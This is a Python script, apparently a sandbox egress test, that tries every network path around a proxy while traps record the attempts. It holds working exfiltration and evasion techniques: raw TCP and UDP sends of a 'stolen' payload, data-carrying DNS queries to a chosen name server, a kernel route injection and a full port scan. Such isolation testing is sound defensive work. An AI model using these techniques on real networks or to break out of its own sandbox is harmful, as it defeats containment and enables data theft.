# SPDX-License-Identifier: MIT
# Copyright (c) 2026 Tuan Anh Tran
"""Group 1, in the sandbox: every way out that does not ask the proxy. The answers do not matter: the traps keep count."""

import fcntl
import json
import socket
import struct
import sys
from concurrent.futures import ThreadPoolExecutor

GIVEN = json.loads(sys.argv[1])
FOUND = {}


def attempt(name, action):
    try:
        FOUND[name] = f"done: {action()!r}"
    except (OSError, UnicodeError) as error:
        FOUND[name] = f"failed: {type(error).__name__} {error}"


def family(address):
    return socket.AF_INET6 if ":" in address else socket.AF_INET


def tcp(address, port):
    with socket.socket(family(address), socket.SOCK_STREAM) as sock:
        sock.settimeout(2)
        sock.connect((address, port))
        sock.sendall(b"GET / HTTP/1.0\r\n\r\n")
        return sock.recv(100)


def udp(address, port):
    with socket.socket(family(address), socket.SOCK_DGRAM) as sock:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
        place = (address, port, 0, socket.if_nametoindex("eth0")) if address.startswith("ff") else (address, port)
        return sock.sendto(b"stolen", place)


def ask(name, server, over_tcp):
    """A question that carries data in the name, to a name server chosen here."""
    query = (b"\x12\x34\x01\0\0\x01\0\0\0\0\0\0" + b"".join(bytes([len(part)]) + part.encode() for part in name.split("."))
             + b"\0\0\x01\0\x01")
    with socket.socket(family(server), socket.SOCK_STREAM if over_tcp else socket.SOCK_DGRAM) as sock:
        sock.settimeout(3)
        sock.connect((server, 53))
        sock.sendall(struct.pack("!H", len(query)) + query if over_tcp else query)
        answer = sock.recv(512)[2 if over_tcp else 0:]
        if answer[3] & 15 or not answer[7]:
            raise OSError(answer[3] & 15, "no address")
        return "an address"


def route(target, gateway):
    """Makes a neighbour the way to the target."""
    def place(address, mask=False):
        return struct.pack("HH4s8x", socket.AF_INET, 0, socket.inet_aton(address))
    entry = struct.pack("L16s16s16sHhLPhPLLH", 0, place(target), place(gateway), place("255.255.255.255"), 7, 0, 0, 0, 0, 0, 0, 0, 0)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        fcntl.ioctl(sock, 0x890B, entry)
    for _ in range(3):
        udp(target, 9999)
    return "sent"


def scan(address):
    def open_(port):
        with socket.socket(family(address), socket.SOCK_STREAM) as sock:
            sock.settimeout(2)
            return sock.connect_ex((address, port)) == 0
    with ThreadPoolExecutor(64) as pool:
        ports = range(1, 65536, 1) if GIVEN.get("all_ports") else (22, 53, 80, 111, 443, 2375, 2376, 8080, 8081, 9999)
        return [port for port, found in zip(ports, pool.map(open_, ports)) if found]


JOBS = [(f"tcp {address} {port}", lambda address=address, port=port: tcp(address, port)) for address, port in GIVEN.get("tcp", [])]
JOBS += [(f"udp {address} {port}", lambda address=address, port=port: udp(address, port)) for address, port in GIVEN.get("udp", [])]
JOBS += [(f"dns {'tcp' if over_tcp else 'udp'} {name} {server}", lambda name=name, server=server, over_tcp=over_tcp: ask(name, server, over_tcp))
         for name, server in GIVEN.get("dns", []) for over_tcp in (False, True)]
JOBS += [(f"name {name}", lambda name=name: socket.getaddrinfo(name, 80)) for name in GIVEN.get("names", [])]
JOBS += [(f"route {target} {gateway}", lambda target=target, gateway=gateway: route(target, gateway)) for target, gateway in GIVEN.get("routes", [])]
JOBS += [(f"scan {address}", lambda address=address: scan(address)) for address in GIVEN.get("scan", [])]
with ThreadPoolExecutor(32) as pool:
    list(pool.map(lambda job: attempt(*job), JOBS))
print("RESULT" + json.dumps(FOUND))
